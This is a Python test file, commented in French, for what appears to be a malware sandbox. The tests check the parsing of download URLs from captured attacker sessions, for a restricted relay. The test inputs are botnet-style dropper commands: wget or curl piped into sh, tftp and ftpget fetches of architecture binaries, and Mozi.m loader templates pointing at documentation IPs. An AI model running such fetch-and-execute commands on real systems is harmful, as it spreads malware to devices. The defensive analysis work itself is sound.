# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

"""#4657 : relais direct du puits restreint aux téléchargements nommés par les commandes de la session ; liste écrite
par l'orchestrateur dans passages/<id>/relais-autorise.json AVANT le démarrage du clone."""
import json
import sys
from pathlib import Path

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
from sas_banc import passage  # noqa: E402
from test_passage import banc  # noqa: E402,F401 — fixture partagée
from test_rejeu import _session  # noqa: E402


def _cles(urls):
    return [(u["schema"], u["hote"], u["port"], u["nom"]) for u in urls]


def test_urls_de_session_formes_reconnues():
    u = passage.urls_de_session([
        "cd /tmp; wget http://198.51.100.7/bins/x86 -O x; curl -s https://Dl.Example.com:8443/a/b.sh?v=1|sh",
        "tftp -g -r mips 203.0.113.5; tftp 203.0.113.6 -c get arm7; busybox tftp -r m68k -l k 203.0.113.7 6969",
        "ftpget -u a -p b 203.0.113.8 local.bin remote.bin && ftpget 203.0.113.9 seul.bin",
        "wget ftp://203.0.113.10/pub/f.arm tftp://203.0.113.11/t.mips",
    ])
    assert _cles(u) == [
        ("http", "198.51.100.7", 80, "x86"), ("https", "dl.example.com", 8443, "b.sh"),
        ("tftp", "203.0.113.5", 69, "mips"), ("tftp", "203.0.113.6", 69, "arm7"), ("tftp", "203.0.113.7", 6969, "m68k"),
        ("ftp", "203.0.113.8", 21, "remote.bin"), ("ftp", "203.0.113.9", 21, "seul.bin"),
        ("ftp", "203.0.113.10", 21, "f.arm"), ("tftp", "203.0.113.11", 69, "t.mips")]


def test_urls_de_session_refus_et_bornes():
    assert passage.urls_de_session([]) == []
    # chemin sans nom de charge, nom hors motif, port hors bornes, doublons, pas une chaîne
    u = passage.urls_de_session(["wget http://h.test/ http://h.test/a/.. http://h.test:0/x http://h.test:70000/x",
                                 "wget http://h.test/x http://h.test/x?y=1", None, 42])
    assert _cles(u) == [("http", "h.test", 80, "x")]
    many = " ".join(f"http://h.test/f{i}" for i in range(100))
    assert len(passage.urls_de_session([many])) == passage.AUTORISE_MAX == 64
    # les requêtes de commande d'un C2 (fq?t=…, agent/poll?token=…) n'y sont que si la session les nomme
    assert passage.urls_de_session(["echo ok"]) == []


def test_liste_ecrite_avant_le_clone_et_format_du_puits(banc, tmp_path):  # noqa: F811
    d = passage.passer(None, 90, banc.c, session=_session(tmp_path))
    f = d / passage.FICHIER_AUTORISE
    lst = json.loads(f.read_text())
    assert lst == {"format": "secubox-sas-banc/relais-autorise/1",
                 "urls": [{"schema": "http", "hote": "198.51.100.7", "port": 80, "nom": "loader.sh", "chemin": "/loader.sh"}]}
    assert oct(f.stat().st_mode & 0o777) == "0o640"
    r = json.loads((d / "rapport.json").read_text())
    assert r["relais_autorise"] == lst["urls"]
    # même format et même borne que le puits Go
    go = (PKG / "internal/puits/autorise.go").read_text()
    assert f'FormatAutorise     = "{passage.FORMAT_AUTORISE}"' in go and "AutoriseEntreesMax = 64" in go
    assert f'FichierAutorise    = "{passage.FICHIER_AUTORISE}"' in go
    # écrite AVANT la création (et donc le démarrage) du clone
    creer = next(a for a in banc.appels() if a["cmd"] == "sudo" and a["args"][2] == "creer")
    assert creer["passage"] == r["id"]


def test_echantillon_seul_liste_vide(banc):  # noqa: F811
    d = passage.passer(banc.echantillon, 90, banc.c)
    assert json.loads((d / passage.FICHIER_AUTORISE).read_text())["urls"] == []


def test_chemin_complet_sans_requete_dans_la_liste():
    """Relecture #4657 : le puits compare et n'envoie à l'amont que ce chemin complet, jamais celui de la charge."""
    from sas_banc import passage as ps
    u = ps.urls_de_session(["cd /tmp; wget http://198.51.100.7/rep/Mozi.m?x=1; tftp -g -r bins.sh 198.51.100.8"])
    assert {"schema": "http", "hote": "198.51.100.7", "port": 80, "nom": "Mozi.m", "chemin": "/rep/Mozi.m"} in u
    assert {"schema": "tftp", "hote": "198.51.100.8", "port": 69, "nom": "bins.sh", "chemin": "/bins.sh"} in u


def test_noms_gabarits_hote_non_litteral():
    """#4666 : chargeurs à hôte-gabarit — le NOM du chemin est littéral, l'hôte ne l'est pas."""
    g = passage.noms_gabarits([
        "wget http://%s:%d/Mozi.m", "tftp -r arm7 ${HOST}", "curl http://198.51.100.7/litteral.sh"])
    assert ("http", 80, "Mozi.m") in g
    # un hôte littéral n'est PAS un gabarit (traité par urls_de_session)
    assert all(nom != "litteral.sh" for _, _, nom in g)


def test_urls_de_session_resout_gabarits_vers_c2_connus():
    """#4666 : « wget http://%s:%d/Mozi.m » résolu vers chaque C2 connu (host:port)."""
    u = passage.urls_de_session(["wget http://%s:%d/Mozi.m"], c2_connus=["198.51.100.7:8080"])
    assert {"schema": "http", "hote": "198.51.100.7", "port": 8080, "nom": "Mozi.m", "chemin": "/Mozi.m"} in u


def test_urls_de_session_gabarit_sans_c2_connu_ne_produit_rien():
    assert passage.urls_de_session(["wget http://%s:%d/Mozi.m"]) == []
    assert passage.urls_de_session(["wget http://%s:%d/Mozi.m"], c2_connus=[]) == []
